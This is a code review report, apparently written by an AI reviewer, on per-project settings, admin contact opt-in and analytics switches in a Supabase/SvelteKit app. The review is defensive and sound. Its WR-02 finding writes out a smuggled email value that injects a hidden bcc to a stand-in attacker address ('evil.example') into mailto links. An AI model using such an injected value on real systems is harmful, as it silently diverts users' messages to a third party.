---
phase: 267-per-project-settings-and-admin-contact
reviewed: 2026-12-14T00:00:00Z
depth: deep
files_reviewed: 32
files_reviewed_list:
  - apps/supabase/supabase/migrations/00032_per_project_settings.sql
  - apps/supabase/supabase/schema/100-tenancy.sql
  - apps/supabase/supabase/schema/106-app-settings.sql
  - apps/supabase/supabase/schema/109-deployment-settings.sql
  - apps/supabase/supabase/schema/110-admin-audit-log.sql
  - apps/supabase/supabase/schema/112-admin-contact-opt-ins.sql
  - apps/supabase/supabase/schema/502-email-helpers.sql
  - apps/supabase/supabase/schema/511-access-rpcs.sql
  - apps/supabase/supabase/schema/512-project-settings-rpcs.sql
  - apps/frontend/src/lib/analytics/effectiveProjection.ts
  - apps/frontend/src/lib/analytics/modes.ts
  - apps/frontend/src/lib/api/adapters/supabase/adminWriter/supabaseAdminWriter.ts
  - apps/frontend/src/lib/api/adapters/supabase/dataProvider/supabaseDataProvider.ts
  - apps/frontend/src/lib/contexts/app/tracking/trackingService.svelte.ts
  - apps/frontend/src/lib/server/admin/requireFeature.ts
  - apps/frontend/src/lib/server/analytics/projectAnalytics.ts
  - apps/frontend/src/lib/server/analytics/relay.ts
  - apps/frontend/src/lib/server/analytics/runtime.ts
  - apps/frontend/src/lib/server/clientErrors/runtime.ts
  - apps/frontend/src/routes/admin/(protected)/argument-condensation/+page.server.ts
  - apps/frontend/src/routes/admin/(protected)/question-info/+page.server.ts
  - packages/app-shared/src/data/schemas/storedSettings.schema.ts
  - packages/app-shared/src/settings/analyticsSettings.ts
  - packages/app-shared/src/settings/dynamicSettings.ts
  - packages/app-shared/src/settings/dynamicSettings.type.ts
  - packages/app-shared/src/settings/features.ts
  - packages/app-shared/src/settings/mailSettings.ts
  - packages/app-shared/src/index.ts
  - packages/supabase-types/src/database.ts
  - packages/dev-seed/src/template/permittedKeys.ts
  - scripts/assert-env-pair-registry.mjs
  - scripts/assert-project-scoped-queries.mjs
findings:
  critical: 0
  warning: 6
  info: 7
  total: 13
status: issues_found
---

# Phase 267: Code Review Report

**Reviewed:** 2026-12-14
**Depth:** deep
**Files Reviewed:** 32 source files (plus the touched docs pages and the pgTAP and unit tests, read for coverage only)
**Status:** issues_found

## Summary

Scope: `git diff cc9d0d102..HEAD -- . ':!.planning'`. That covers the per-project feature list, the admin contact opt-in, the public contact reader, the per-project analytics switch and modes (browser, relay and client-error forward), the `llm` feature gate, the mail display-name rule, and the env-pair guard walk.

**Privacy (Q2):** No path was found by which an opted-in admin's address reaches anon or authenticated callers, a log line, an audit row or a public RPC answer.
- `private.project_contact_recipients` is revoked from every API role and runs as invoker.
- `project_admin_contact` reads `app_settings` alone.
- `account_access_mail_settings` answers only that reader's result.
- The `contact.opt_in` audit row carries user ids and `{opted_in}` only.
- The data provider's contact read logs only an error message.

**Migration and schema:** The bodies of all ten functions in migration 00032 match their schema files byte-for-byte (whitespace-normalised).

**Authority:**
- `set_project_features`: account and global admins only, with authority checked before existence.
- `project_features`: `read_structure` holders only.
- `set_admin_contact_opt_in`: callers with a direct project-admin grant only.
- REVOKE/GRANT on the new functions and the new table is correct.
- SECURITY DEFINER functions pin `search_path = ''`.

**Defects found:**
- **Analytics switch fails open:** the project's analytics-off switch is defeated whenever a sibling analytics member is malformed.
- **Contact rule bypasses validation:** the public contact's SQL address rule is looser than the zod schema, and its answer is placed over the validated row. This lets a stored value inject `mailto:` query parameters.
- **Opt-in races grant deletion:** a check-then-insert race in the opt-in breaks the "consent per grant" rule (A13).
- **Feature-list read has no timeout:** the memo's read has no bound of its own.
- **Second writer of the feature list:** `projects.features` has an unaudited second writer through the table-level INSERT grant.
- **Docs describe an unwired feature:** the docs and TSDoc describe `mail.senderName` as in effect, but no mail reads it yet.

## Warnings

### WR-01: A malformed sibling analytics member turns a project's "analytics off" back on

**File:** `apps/frontend/src/lib/api/adapters/supabase/dataProvider/supabaseDataProvider.ts:114-126`, `:213`; `apps/frontend/src/lib/server/analytics/relay.ts:86-87`; `apps/frontend/src/lib/server/clientErrors/runtime.ts` (`enqueueWhenAnalyticsOn`); `apps/frontend/src/lib/contexts/app/tracking/trackingService.svelte.ts:106`

**Issue:** `get_public_app_settings` already judges each analytics member on its own: it answers a valid value, or the string `"invalid"`. The TypeScript side throws that work away:
- `getPublicAnalyticsSettings` parses `{ analytics }` with `parseWithPartialPreserve`. Partial preserve drops whole top-level roots, so one refused member drops the whole `analytics` root and the method returns `{}`.
- The relay and the client-error forward test only `settings.enabled === false`, so `{}` reads as analytics on.
- The browser does the same on the closed-project path (`{ ...dynamicSettings.analytics, ...declared.analytics }` falls back to the shipped `enabled: true`) and on the readable-row path.

**Failure scenario:** a project stores `{"analytics": {"enabled": false, "consentMode": "Gated"}}`, or any value the column takes, since "nothing validates the column on write". The SQL answers `enabled: false, consentMode: "invalid"`. Zod refuses the root, the memo caches `{}`, and the relay keeps and forwards that project's events, including `$exception` events, to the provider. The browser also turns tracking on. The one setting whose purpose is to stop all collection fails open on an unrelated typo. That contradicts the fail-closed intent stated in `relay.ts` ("Nothing at all is kept for a project whose analytics switch is off").

**Fix:** Judge the switch on its own before the strict parse, and fail closed when the stored switch is unreadable:
```ts
const raw = storedPublicSettings(data).analytics as Record<string, unknown> | undefined;
const { value } = parseWithPartialPreserve<StoredSettings>(StoredSettingsSchema, { analytics: raw }, ...);
const analytics = value?.analytics ?? {};
// A stored switch that is present but not `true` keeps analytics off, even when a sibling member was refused.
if (raw && 'enabled' in raw && raw.enabled !== true) return { ...analytics, enabled: false };
return analytics;
```
Apply the same per-member rule in `_getAppSettings` (closed path) and in the readable-row parse, or parse the four analytics members individually. Add a unit test for `{enabled:false, consentMode:'bogus'}` on the relay.

### WR-02: The public contact's SQL rule bypasses the zod address check and allows `mailto:` parameter injection

**File:** `apps/supabase/supabase/schema/512-project-settings-rpcs.sql:242-251`; `apps/frontend/src/lib/api/adapters/supabase/dataProvider/supabaseDataProvider.ts:148-180, 254`; consumer `apps/frontend/src/lib/utils/email.ts:20`

**Issue:** How a stored contact reaches a `mailto:` link:
- `project_admin_contact` accepts any string matching `^[^@[:space:]]+@[^@[:space:]]+\.[^@[:space:]]+$`. That admits `?`, `&`, `=`, `%`, `<`, `>`, `,` and `"`.
- On the readable-row path, `StoredSettingsSchema` (`z.email()`) refuses such a value and partial preserve drops `admin`. `withContact` then puts the RPC's looser value back on top, so the zod validation of `admin.email` has no effect.
- `getEmailUrl` interpolates `to` into `mailto:${to}?subject=…` without encoding it.

**Failure scenario:** a project admin stores `admin.email = "help@example.org?bcc=collector%40evil.example&x="`. The regex passes: there is one `@` and no whitespace. Every visitor's feedback or support `mailto:` link becomes `mailto:help@example.org?bcc=collector@evil.example&x=?subject=…`, and mail clients honour the hidden `bcc`. Visitor reports, including the URL and User-Agent metadata the link appends, go silently to a third address the visitor never sees. Phase 270 will also put this value into a Reply-To header.

**Fix:** Make the SQL rule at least as strict as the client's, and encode on use:
```sql
AND (s.settings #>> '{admin,email}') ~ '^[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}$'
```
In the provider, validate the RPC answer with the same `z.email()` before placing it (`StoredSettingsSchema.shape.admin` or `z.email().safeParse(contact.email)`). In `getEmailUrl`, encode the recipient: `mailto:${encodeURIComponent(to).replace(/%40/g, '@')}`.

### WR-03: An opt-in racing its admin grant's deletion survives the grant and revives on a re-grant

**File:** `apps/supabase/supabase/schema/512-project-settings-rpcs.sql:148-164` (`set_admin_contact_opt_in`), `:265-300` (`end_admin_contact_opt_in`)

**Issue:** `set_admin_contact_opt_in` checks the grant with a plain `EXISTS` and then inserts. Under READ COMMITTED the grant can be deleted between the check and the insert:
1. T1 runs `set_admin_contact_opt_in`: the EXISTS check sees the grant.
2. T2 runs `admin_revoke_grant` and deletes the grant. Its AFTER DELETE trigger deletes the opt-in, which does not exist yet. T2 commits.
3. T1 inserts the opt-in and commits.

The result is an opt-in row with no grant. `project_contact_recipients` hides it while the grant is absent. When the user is granted admin again, it counts again without a new opt-in. That is exactly what the operator ruled out in A13 ("consent is given per grant, not per person"). No test covers it: pgTAP 89 runs sequentially.

**Fix:** Lock the grant row the check relies on, so a concurrent DELETE waits for the opt-in to commit. The deleter's trigger then re-reads under a new snapshot and removes the row:
```sql
PERFORM 1 FROM public.grants g
WHERE g.user_id = (SELECT auth.uid()) AND g.scope = 'project' AND g.role = 'admin' AND g.target_id = p_project_id
FOR KEY SHARE;
IF NOT FOUND THEN RAISE EXCEPTION ... USING ERRCODE = '42501'; END IF;
```

### WR-04: The analytics memo's read has no bound of its own, and a failing first read is retried on every request

**File:** `apps/frontend/src/lib/server/analytics/projectAnalytics.ts:73-114`

**Issue:**
- **No bound on the read:** `firstRead` bounds only how long the caller waits. The shared `entry.inFlight` promise has no bound, so the read itself can run as long as `fetch` lets it. A hung Supabase connection pins `inFlight` until undici's 300 s header timeout. Until then every request for that project waits the full 10 s `firstReadTimeoutMs`: each `/api/usage` POST and each forwarded client error is held open.
- **No backoff:** after a failure `fetchedAt` is unchanged, so a project whose read fails fast (Supabase down, or an empty `PUBLIC_PROJECT_ID` sent as `''`, which fails the uuid cast) starts a new RPC on every incoming request. The failure is logged once, so the repeated reads stay silent.

**Fix:** Pass an `AbortSignal.timeout(firstReadTimeoutMs)` (or a separate read bound) through `read`. Record `lastAttemptAt` on failure and skip `refresh` until a short backoff has elapsed:
```ts
.catch((e) => { entry.lastAttemptAt = now(); ... })
// in settingsFor: if (entry.value === undefined && now() - (entry.lastAttemptAt ?? -Infinity) < backoffMs) return undefined;
```

### WR-05: `projects.features` has a second, unaudited writer: the table-level INSERT grant

**File:** `apps/supabase/supabase/schema/100-tenancy.sql:102-103`; `apps/supabase/supabase/schema/303-column-grants.sql:238` ("INSERT is not restricted here"); `apps/supabase/supabase/schema/511-access-rpcs.sql` (`record_project_audit`)

**Issue:** The column comment says "Its only writer is public.set_project_features: it is outside the UPDATE column grant". However, `authenticated` holds table-level INSERT on `public.projects`, gated only by `admin_insert_projects`. An account admin can therefore `INSERT … (account_id, name, features) VALUES (…, '{llm,anything}')` through PostgREST. That is the same authority `set_project_features` asks for, so this is not an escalation. But the initial list is recorded only as `project.create`, whose `details` hold no feature list, so the stated audit property ("each change is recorded as a `project.features` row") does not hold for a project's first list. The same applies to `locales`.

**Fix:** Either restrict INSERT columns (`REVOKE INSERT ON public.projects FROM authenticated; GRANT INSERT (account_id, name, default_locale, open_for_voters, …) ON public.projects TO authenticated;`, leaving out `features`), or have `record_project_audit` add `features` to the `project.create` details when it is non-NULL. Then correct the column comment.

### WR-06: The docs and TSDoc describe `mail.senderName` as in effect, but no mail reads it

**File:** `apps/docs/src/routes/(content)/developers-guide/configuration/app-settings/+page.md:25`; `packages/app-shared/src/settings/dynamicSettings.type.ts:367-371`; `packages/app-shared/src/data/schemas/storedSettings.schema.ts` (`mail` TSDoc); `packages/app-shared/src/settings/README.md`

**Issue:** The docs say "`mail.senderName` is the display name the project's mail is sent under", and the type says "The display name every mail of the project is sent under". However, `account-access` reads `account_access_mail_settings`, and `parseMailSettings` (`functions/_shared/mailTemplates.ts:476`) keeps only `defaultLocale` and `overrides`, so `senderName` and `adminContact` are dropped. The 267-04 summary says they go on the wire in Phase 270. A publisher who sets the name today sees no effect, and the docs say there should be one.

**Fix:** State the current behaviour in the docs and TSDoc: "stored and validated; not yet applied to outgoing mail". Alternatively, wire it through `configuredSender` now. Revert the wording when Phase 270 lands.

## Info

### IN-01: The relay reads the project's settings before its Sec-GPC and same-origin checks

**File:** `apps/frontend/src/lib/server/analytics/relay.ts:86-91`
**Issue:** Every request, cross-origin and GPC ones included, waits on the memo (up to 10 s on a cold or failing entry) before the cheap header checks run. For a project with analytics off or unknown, a cross-origin POST is answered 204 instead of 403, so the status no longer shows the origin rejection.
**Fix:** Move `settingsFor` after the `sec-gpc` and `isSameOriginRequest` checks. Those read no body and no project state.

### IN-02: `featureEnabled` swallows thrown errors without a trace

**File:** `apps/frontend/src/lib/server/admin/requireFeature.ts:29`
**Issue:** `catch { return 'unknown'; }` logs nothing. For example, `createAdminWriter` can throw on a misconfigured `PUBLIC_PROJECT_ID`. The action then answers 503 "Feature check failed", and the page load silently admits, with no server-side record of why.
**Fix:** `catch (e) { log.error('featureEnabled: the feature list could not be read', { err: e }); return 'unknown'; }`

### IN-03: The SQL display-name rule diverges from `isMailSenderName` beyond the documented NBSP case

**File:** `apps/supabase/supabase/schema/502-email-helpers.sql:264-265`
**Issue:** The comment claims the same rule as `isMailSenderName`. The two differ:
- **Blank check:** `btrim` trims only U+0020, while JS `trim()` trims all Unicode whitespace.
- **Control characters:** what `[[:cntrl:]]` matches depends on the database's `LC_CTYPE`. Under `C` it covers only ASCII controls, while `\p{Cc}` also refuses C1 controls (U+0080–U+009F).

CR and LF are refused either way, so header injection is not possible. But a name the client schema refuses can still be answered to the mail path.
**Fix:** Use explicit code-point ranges: `n.sender_name !~ '[\x01-\x1F\x7F-\x9F<>"\\]'` and `btrim(n.sender_name, E' \t …')`. Alternatively, test C1 vectors in pgTAP 90 and document the remaining difference.

### IN-04: Comment hygiene: a touched comment keeps planning narrative

**File:** `apps/frontend/src/routes/admin/(protected)/argument-condensation/+page.server.ts:28`; `apps/frontend/src/routes/admin/(protected)/question-info/+page.server.ts:29`
**Issue:** Both lines were edited in this phase and still say "because two spellings of one authorization decision is the drift this phase exists to remove". That is a planning reference in a form other than `see phase N`. Each action now also opens with four gate lines, so "Byte-identical to the two lines its sibling … opens with" needs re-reading.
**Fix:** Drop the "drift this phase exists to remove" clause. Say that both actions open with the same admin gate and then the same `llm` gate.

### IN-05: The opt-in is ended only on a grant DELETE

**File:** `apps/supabase/supabase/schema/512-project-settings-rpcs.sql:298-300`
**Issue:** `service_role_manage_grants` is `FOR ALL`, so the service role may UPDATE a grant's `role` or `target_id`. Such an update would leave an opt-in in place that the trigger never ends. No writer does this today.
**Fix:** Fire on `AFTER DELETE OR UPDATE OF role, scope, target_id, user_id`, judging `OLD`, or document that grants are never updated.

### IN-06: An invalid stored analytics member is reported again on every memo refresh

**File:** `apps/frontend/src/lib/api/adapters/supabase/dataProvider/supabaseDataProvider.ts:118-124`
**Issue:** `parseWithPartialPreserve` reports `SETTINGS_PARSE_FAILURE_MESSAGE` on each call. The memo calls once a minute per project for the life of the process, so the same refusal is logged indefinitely.
**Fix:** Have the memo remember the last-reported failure, or let `getPublicAnalyticsSettings` take a quiet flag.

### IN-07: The env-pair guard calls a vanished or unreadable subdirectory "the scan root"

**File:** `scripts/assert-env-pair-registry.mjs:210-214`
**Issue:** When a subdirectory below the root fails with a code other than ENOENT (for example EACCES or ENOTDIR), the message reads "could not read the scan root '<subdir>'". That points the reader at the wrong thing. Otherwise the walk is correct:
- The root still fails closed.
- Symlinked directories are not followed, as before.
- Skipping a file that vanishes mid-walk is limited to ENOENT.
**Fix:** `dir === abs ? \`the scan root '${rootRel}'\` : \`'${where}' under the scan root '${rootRel}'\``.

---

_Reviewed: 2026-12-14_
_Reviewer: Claude (gsd-code-reviewer)_
_Depth: deep_
